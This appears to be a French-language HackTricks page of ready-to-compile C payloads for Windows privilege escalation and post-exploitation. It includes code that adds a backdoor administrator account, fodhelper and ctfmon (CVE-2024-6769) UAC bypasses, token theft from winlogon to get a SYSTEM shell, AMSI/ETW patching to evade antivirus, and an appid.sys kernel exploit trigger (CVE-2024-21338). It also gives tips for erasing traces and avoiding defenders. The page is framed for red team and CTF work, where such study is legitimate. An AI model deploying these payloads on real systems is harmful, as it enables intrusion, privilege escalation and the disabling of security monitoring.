# <span class="translation-source-anchor" id="windows-c-payloads"></span>Charges utiles C pour Windows

{{#include ../../banners/hacktricks-training.md}}

Cette page rassemble des **extraits de code C compacts et autonomes** , pratiques pour l’élévation de privilèges locale sous Windows ou après une compromission.  Chaque charge utile est conçue pour être **facile à copier-coller**, ne nécessite que l’API Windows et l’environnement d’exécution C, et peut être compilée avec `i686-w64-mingw32-gcc` (x86) ou `x86_64-w64-mingw32-gcc` (x64).

> ⚠️  Ces charges utiles supposent que le processus dispose déjà des privilèges minimaux nécessaires pour effectuer l’action (par ex. `SeDebugPrivilege`, `SeImpersonatePrivilege` ou un contexte d’intégrité moyenne pour contourner l’UAC).  Elles sont destinées aux **contextes red team ou CTF** , où l’exploitation d’une vulnérabilité a permis d’obtenir l’exécution de code natif arbitraire.

---

## <span class="translation-source-anchor" id="add-local-administrator-user"></span>Ajouter un utilisateur administrateur local

```c
// i686-w64-mingw32-gcc -s -O2 -o addadmin.exe addadmin.c
#include <stdlib.h>
int main(void) {
    system("net user hacker Hacker123! /add");
    system("net localgroup administrators hacker /add");
    return 0;
}
```

---

## <span class="translation-source-anchor" id="uac-bypass--fodhelperexe-registry-hijack-medium--high-integrity"></span>Contournement de l’UAC – détournement du registre de `fodhelper.exe` (intégrité moyenne → élevée)
Lorsque le binaire de confiance **`fodhelper.exe`** est exécuté, il interroge le chemin de registre ci-dessous **sans filtrer le verbe `DelegateExecute`**.  En plaçant notre commande sous cette clé, un attaquant peut contourner l’UAC *sans* déposer de fichier sur le disque.<sup>[[1]](#references)</sup>

*Chemin de registre interrogé par `fodhelper.exe`*
```
HKCU\Software\Classes\ms-settings\Shell\Open\command
```
Un PoC minimal qui ouvre un `cmd.exe` avec des privilèges élevés :

```c
// x86_64-w64-mingw32-gcc -municode -s -O2 -o uac_fodhelper.exe uac_fodhelper.c
#define _CRT_SECURE_NO_WARNINGS
#include <windows.h>
#include <stdlib.h>
#include <stdio.h>
#include <string.h>

int main(void) {
    HKEY hKey;
    const char *payload = "C:\\Windows\\System32\\cmd.exe"; // change to arbitrary command

    // 1. Create the vulnerable registry key
    if (RegCreateKeyExA(HKEY_CURRENT_USER,
        "Software\\Classes\\ms-settings\\Shell\\Open\\command", 0, NULL, 0,
        KEY_WRITE, NULL, &hKey, NULL) == ERROR_SUCCESS) {

        // 2. Set default value => our payload
        RegSetValueExA(hKey, NULL, 0, REG_SZ,
            (const BYTE*)payload, (DWORD)strlen(payload) + 1);

        // 3. Empty "DelegateExecute" value = trigger (")
        RegSetValueExA(hKey, "DelegateExecute", 0, REG_SZ,
            (const BYTE*)"", 1);

        RegCloseKey(hKey);

        // 4. Launch auto-elevated binary
        system("fodhelper.exe");
    }
    return 0;
}
```
*Testé sur Windows 10 22H2 et Windows 11 23H2 (correctifs de juillet 2025). Le contournement fonctionne toujours, car Microsoft n’a pas corrigé l’absence de vérification d’intégrité dans le chemin `DelegateExecute`.*

---

## <span class="translation-source-anchor" id="uac-bypass--activation-context-cache-poisoning-ctfmonexe-cve-2024-6769"></span>Contournement de l’UAC – empoisonnement du cache des contextes d’activation (`ctfmon.exe`, CVE-2024-6769)
Le remappage de lecteur et l’empoisonnement du cache de contexte d’activation fonctionnent toujours sur les versions corrigées de Windows 10/11, car `ctfmon.exe` s’exécute comme un processus d’interface utilisateur de confiance à intégrité élevée, qui charge sans problème depuis le lecteur `C:` usurpé par l’appelant et réutilise les redirections de DLL mises en cache par `CSRSS`. La procédure d’exploitation est la suivante : rediriger `C:` vers un espace de stockage contrôlé par l’attaquant, déposer un fichier `msctf.dll` piégé, lancer `ctfmon.exe` pour obtenir une intégrité élevée, puis demander à `CSRSS` de mettre en cache un manifeste qui redirige une DLL utilisée par un binaire à élévation automatique (par ex. `fodhelper.exe`) afin que le prochain lancement hérite de votre charge utile sans invite UAC.<sup>[[5]](#references)</sup>

Flux de travail pratique :
1. Préparez une arborescence `%SystemRoot%\System32` factice et copiez-y le binaire légitime que vous prévoyez de détourner (souvent `ctfmon.exe`).
2. Utilisez `DefineDosDevice(DDD_RAW_TARGET_PATH)` pour remapper `C:` dans votre processus, en conservant `DDD_NO_BROADCAST_SYSTEM` afin que la modification reste locale.
3. Déposez votre DLL et votre manifeste dans l’arborescence factice, appelez `CreateActCtx/ActivateActCtx` pour placer le manifeste dans le cache des contextes d’activation, puis lancez le binaire à élévation automatique afin qu’il charge la DLL redirigée directement dans votre shellcode.
4. Supprimez l’entrée du cache (`sxstrace ClearCache`) ou redémarrez une fois terminé pour effacer les traces de l’attaquant.

<details>
<summary>C - Assistant d’empoisonnement du manifeste et de faux lecteur (CVE-2024-6769)</summary>

```c
#define WIN32_LEAN_AND_MEAN
#include <windows.h>
#include <shlwapi.h>
#pragma comment(lib, "shlwapi.lib")

BOOL WriteWideFile(const wchar_t *path, const wchar_t *data) {
    HANDLE h = CreateFileW(path, GENERIC_WRITE, 0, NULL, CREATE_ALWAYS, FILE_ATTRIBUTE_NORMAL, NULL);
    if (h == INVALID_HANDLE_VALUE) return FALSE;
    DWORD bytes = (DWORD)(wcslen(data) * sizeof(wchar_t));
    BOOL ok = WriteFile(h, data, bytes, &bytes, NULL);
    CloseHandle(h);
    return ok;
}

int wmain(void) {
    const wchar_t *stage = L"C:\\Users\\Public\\fakeC\\Windows\\System32";
    SHCreateDirectoryExW(NULL, stage, NULL);
    CopyFileW(L"C:\\Windows\\System32\\ctfmon.exe", L"C:\\Users\\Public\\fakeC\\Windows\\System32\\ctfmon.exe", FALSE);
    CopyFileW(L".\\msctf.dll", L"C:\\Users\\Public\\fakeC\\Windows\\System32\\msctf.dll", FALSE);

    DefineDosDeviceW(DDD_RAW_TARGET_PATH | DDD_NO_BROADCAST_SYSTEM,
                     L"C:", L"\\??\\C:\\Users\\Public\\fakeC");

    const wchar_t manifest[] =
        L"<?xml version='1.0' encoding='UTF-8' standalone='yes'?>"
        L"<assembly xmlns='urn:schemas-microsoft-com:asm.v1' manifestVersion='1.0'>"
        L" <dependency><dependentAssembly>"
        L"  <assemblyIdentity name='Microsoft.Windows.Common-Controls' version='6.0.0.0'"
        L"   processorArchitecture='amd64' publicKeyToken='6595b64144ccf1df' language='*' />"
        L"  <file name='advapi32.dll' loadFrom='C:\\Users\\Public\\fakeC\\Windows\\System32\\msctf.dll' />"
        L" </dependentAssembly></dependency></assembly>";
    WriteWideFile(L"C:\\Users\\Public\\fakeC\\payload.manifest", manifest);

    ACTCTXW act = { sizeof(act) };
    act.lpSource = L"C:\\Users\\Public\\fakeC\\payload.manifest";
    ULONG_PTR cookie = 0;
    HANDLE ctx = CreateActCtxW(&act);
    ActivateActCtx(ctx, &cookie);

    STARTUPINFOW si = { sizeof(si) };
    PROCESS_INFORMATION pi = { 0 };
    CreateProcessW(L"C:\\Windows\\System32\\ctfmon.exe", NULL, NULL, NULL, FALSE, 0, NULL, NULL, &si, &pi);

    WaitForSingleObject(pi.hProcess, 2000);
    DefineDosDeviceW(DDD_REMOVE_DEFINITION, L"C:", L"\\??\\C:\\Users\\Public\\fakeC");
    return 0;
}
```

</details>

Conseil de nettoyage : après avoir obtenu un shell SYSTEM, lancez `sxstrace Trace -logfile %TEMP%\sxstrace.etl`, puis `sxstrace Parse` pendant les tests. Si votre manifeste apparaît dans le journal, les défenseurs peuvent le voir aussi : changez donc les chemins à chaque exécution.

---

## <span class="translation-source-anchor" id="spawn-system-shell-via-token-duplication-sedebugprivilege--seimpersonateprivilege"></span>Lancer un shell SYSTEM via duplication de jeton (`SeDebugPrivilege` + `SeImpersonatePrivilege`)
Si le processus actuel détient **à la fois** les privilèges `SeDebug` et `SeImpersonate` (cas courant pour de nombreux comptes de service), vous pouvez voler le jeton de `winlogon.exe`, le dupliquer et démarrer un processus avec élévation de privilèges :

```c
// x86_64-w64-mingw32-gcc -O2 -o system_shell.exe system_shell.c -ladvapi32 -luser32
#include <windows.h>
#include <tlhelp32.h>
#include <stdio.h>

DWORD FindPid(const wchar_t *name) {
    PROCESSENTRY32W pe = { .dwSize = sizeof(pe) };
    HANDLE snap = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    if (snap == INVALID_HANDLE_VALUE) return 0;
    if (!Process32FirstW(snap, &pe)) return 0;
    do {
        if (!_wcsicmp(pe.szExeFile, name)) {
            DWORD pid = pe.th32ProcessID;
            CloseHandle(snap);
            return pid;
        }
    } while (Process32NextW(snap, &pe));
    CloseHandle(snap);
    return 0;
}

int wmain(void) {
    DWORD pid = FindPid(L"winlogon.exe");
    if (!pid) return 1;

    HANDLE hProc   = OpenProcess(PROCESS_QUERY_LIMITED_INFORMATION, FALSE, pid);
    HANDLE hToken  = NULL, dupToken = NULL;

    if (OpenProcessToken(hProc, TOKEN_DUPLICATE | TOKEN_ASSIGN_PRIMARY | TOKEN_QUERY, &hToken) &&
        DuplicateTokenEx(hToken, TOKEN_ALL_ACCESS, NULL, SecurityImpersonation, TokenPrimary, &dupToken)) {

        STARTUPINFOW si = { .cb = sizeof(si) };
        PROCESS_INFORMATION pi = { 0 };
        if (CreateProcessWithTokenW(dupToken, LOGON_WITH_PROFILE,
                L"C\\\\Windows\\\\System32\\\\cmd.exe", NULL, CREATE_NEW_CONSOLE,
                NULL, NULL, &si, &pi)) {
            CloseHandle(pi.hProcess);
            CloseHandle(pi.hThread);
        }
    }
    if (hProc) CloseHandle(hProc);
    if (hToken) CloseHandle(hToken);
    if (dupToken) CloseHandle(dupToken);
    return 0;
}
```
Pour une explication plus détaillée de son fonctionnement, voir :

{{#ref}}
sedebug-+-seimpersonate-copy-token.md
{{#endref}}

---

## <span class="translation-source-anchor" id="in-memory-amsi--etw-patch-defence-evasion"></span>Correctif AMSI et ETW en mémoire (évasion des défenses)
La plupart des moteurs antivirus/EDR modernes s’appuient sur **AMSI** et **ETW** pour inspecter les comportements malveillants. Corriger ces deux interfaces dès le début, dans le processus actuel, empêche l’analyse des charges utiles basées sur des scripts (p. ex. PowerShell, JScript).<sup>[[2]](#references)</sup>

```c
// gcc -o patch_amsi.exe patch_amsi.c -lntdll
#define _CRT_SECURE_NO_WARNINGS
#include <windows.h>
#include <stdio.h>

void Patch(BYTE *address) {
    DWORD oldProt;
    // mov eax, 0x80070057 ; ret  (AMSI_RESULT_E_INVALIDARG)
    BYTE patch[] = { 0xB8, 0x57, 0x00, 0x07, 0x80, 0xC3 };
    VirtualProtect(address, sizeof(patch), PAGE_EXECUTE_READWRITE, &oldProt);
    memcpy(address, patch, sizeof(patch));
    VirtualProtect(address, sizeof(patch), oldProt, &oldProt);
}

int main(void) {
    HMODULE amsi  = LoadLibraryA("amsi.dll");
    HMODULE ntdll = GetModuleHandleA("ntdll.dll");

    if (amsi)  Patch((BYTE*)GetProcAddress(amsi,  "AmsiScanBuffer"));
    if (ntdll) Patch((BYTE*)GetProcAddress(ntdll, "EtwEventWrite"));

    MessageBoxA(NULL, "AMSI & ETW patched!", "OK", MB_OK);
    return 0;
}
```
*Le correctif ci-dessus est limité au processus ; démarrer un nouveau processus PowerShell après l’avoir appliqué permettra son exécution sans inspection par AMSI/ETW.*

---

## <span class="translation-source-anchor" id="create-child-as-protected-process-light-ppl"></span>Créer un processus enfant en tant que processus protégé léger (PPL)
Demandez un niveau de protection PPL pour un processus enfant au moment de sa création à l’aide de `STARTUPINFOEX` + `PROC_THREAD_ATTRIBUTE_PROTECTION_LEVEL`. Il s’agit d’une API documentée, qui ne réussira que si l’image cible est signée pour la classe de signataire demandée (Windows/WindowsLight/Antimalware/LSA/WinTcb).<sup>[[3]](#references)[[4]](#references)</sup>

```c
// x86_64-w64-mingw32-gcc -O2 -o spawn_ppl.exe spawn_ppl.c
#include <windows.h>

int wmain(void) {
    STARTUPINFOEXW si = {0};
    PROCESS_INFORMATION pi = {0};
    si.StartupInfo.cb = sizeof(si);

    SIZE_T attrSize = 0;
    InitializeProcThreadAttributeList(NULL, 1, 0, &attrSize);
    si.lpAttributeList = (PPROC_THREAD_ATTRIBUTE_LIST)HeapAlloc(GetProcessHeap(), 0, attrSize);
    InitializeProcThreadAttributeList(si.lpAttributeList, 1, 0, &attrSize);

    DWORD lvl = PROTECTION_LEVEL_ANTIMALWARE_LIGHT; // choose the desired level
    UpdateProcThreadAttribute(si.lpAttributeList, 0,
        PROC_THREAD_ATTRIBUTE_PROTECTION_LEVEL,
        &lvl, sizeof(lvl), NULL, NULL);

    if (!CreateProcessW(L"C\\\Windows\\\System32\\\notepad.exe", NULL, NULL, NULL, FALSE,
                        EXTENDED_STARTUPINFO_PRESENT, NULL, NULL, &si.StartupInfo, &pi)) {
        // likely ERROR_INVALID_IMAGE_HASH (577) if the image is not properly signed for that level
        return 1;
    }
    DeleteProcThreadAttributeList(si.lpAttributeList);
    HeapFree(GetProcessHeap(), 0, si.lpAttributeList);
    CloseHandle(pi.hThread);
    CloseHandle(pi.hProcess);
    return 0;
}
```

Niveaux les plus couramment utilisés :
- `PROTECTION_LEVEL_WINDOWS_LIGHT` (2)
- `PROTECTION_LEVEL_ANTIMALWARE_LIGHT` (3)
- `PROTECTION_LEVEL_LSA_LIGHT` (4)

Vérifiez le résultat avec Process Explorer/Process Hacker en consultant la colonne Protection.

---

## <span class="translation-source-anchor" id="local-service---kernel-via-appidsys-smart-hash-ioctl-0x22a018-cve-2024-21338"></span>Local Service -> Kernel via le Smart-Hash de `appid.sys` (`IOCTL 0x22A018`, CVE-2024-21338)
`appid.sys` expose un objet de périphérique (`\\.\\AppID`) dont le code IOCTL de maintenance du smart-hash accepte des pointeurs de fonction fournis par l’utilisateur dès lors que l’appelant s’exécute sous `LOCAL SERVICE` ; Lazarus exploite cette faille pour désactiver PPL et charger des pilotes arbitraires, les équipes red team devraient donc disposer d’un déclencheur prêt à l’emploi pour leurs tests en laboratoire.<sup>[[6]](#references)</sup>

Remarques opérationnelles :
- Vous avez toujours besoin d’un jeton `LOCAL SERVICE`. Volez-le à `Schedule` ou à `WdiServiceHost` à l’aide de `SeImpersonatePrivilege`, puis empruntez cette identité avant d’accéder au périphérique afin que les vérifications ACL aboutissent.
- Le code IOCTL `0x22A018` attend une structure contenant deux pointeurs de rappel (longueur de requête + fonction de lecture). Faites-les pointer tous les deux vers des stubs en mode utilisateur qui préparent un écrasement de jeton ou mappent des primitives ring-0, mais laissez les tampons en RWX afin que KernelPatchGuard ne provoque pas de plantage en cours de chaîne.
- Après réussite, cessez l’emprunt d’identité et révoquez le handle du périphérique ; les défenseurs recherchent désormais les handles `Device\\AppID` inattendus. Fermez-le immédiatement dès que les privilèges sont obtenus.

<details>
<summary>C - Déclencheur minimal pour l’exploitation du smart-hash de `appid.sys`</summary>

```c
#define WIN32_LEAN_AND_MEAN
#include <windows.h>
#include <stdio.h>

typedef struct _APPID_SMART_HASH {
    ULONGLONG UnknownCtx[4];
    PVOID QuerySize;   // called first
    PVOID ReadBuffer;  // called with size returned above
    BYTE  Reserved[0x40];
} APPID_SMART_HASH;

DWORD WINAPI KernelThunk(PVOID ctx) {
    // map SYSTEM shellcode, steal token, etc.
    return 0;
}

int wmain(void) {
    HANDLE hDev = CreateFileW(L"\\\\.\\AppID", GENERIC_WRITE, FILE_SHARE_READ, NULL, OPEN_EXISTING, 0, NULL);
    if (hDev == INVALID_HANDLE_VALUE) {
        printf("[-] CreateFileW failed: %lu\n", GetLastError());
        return 1;
    }

    APPID_SMART_HASH in = {0};
    in.QuerySize = KernelThunk;
    in.ReadBuffer = KernelThunk;

    DWORD bytes = 0;
    if (!DeviceIoControl(hDev, 0x22A018, &in, sizeof(in), NULL, 0, &bytes, NULL)) {
        printf("[-] DeviceIoControl failed: %lu\n", GetLastError());
    }
    CloseHandle(hDev);
    return 0;
}
```

</details>

Correctif minimal pour une version opérationnelle : mappez une section RWX avec `VirtualAlloc`, copiez-y votre stub de duplication de jeton, définissez `KernelThunk = section` et, une fois `DeviceIoControl` retourné, vous devriez disposer des privilèges SYSTEM, même sous PPL.

---

## <span class="translation-source-anchor" id="references"></span>Références

- [1] [Première entrée : bienvenue et contournement de l’UAC sans fichier (fodhelper.exe / ms-settings DelegateExecute)](https://winscripting.blog/2017/05/12/first-entry-welcome-and-uac-bypass/)
- [2] [Contournement d’AMSI par modification de la mémoire](https://rastamouse.me/memory-patching-amsi-bypass/)
- [3] [CreateProcessAsPPL – lanceur minimal de processus PPL](https://github.com/2x7EQ13/CreateProcessAsPPL)
- [4] [Fonction UpdateProcThreadAttribute (applications Win32) - Microsoft Learn](https://learn.microsoft.com/en-us/windows/win32/api/processthreadsapi/nf-processthreadsapi-updateprocthreadattribute)
- [5] [Une nouvelle chaîne d’exploitation permet de contourner l’UAC de Windows](https://www.darkreading.com/vulnerabilities-threats/exploit-chain-windows-uac-bypass)
- [6] [Lazarus et le rootkit FudModule : au-delà du BYOVD avec une vulnérabilité zero-day permettant de passer des privilèges administrateur au noyau](https://www.gendigital.com/blog/insights/research/lazarus-and-the-fudmodule-rootkit-beyond-byovd-with-an-admin-to-kernel-zero-day)

{{#include ../../banners/hacktricks-training.md}}
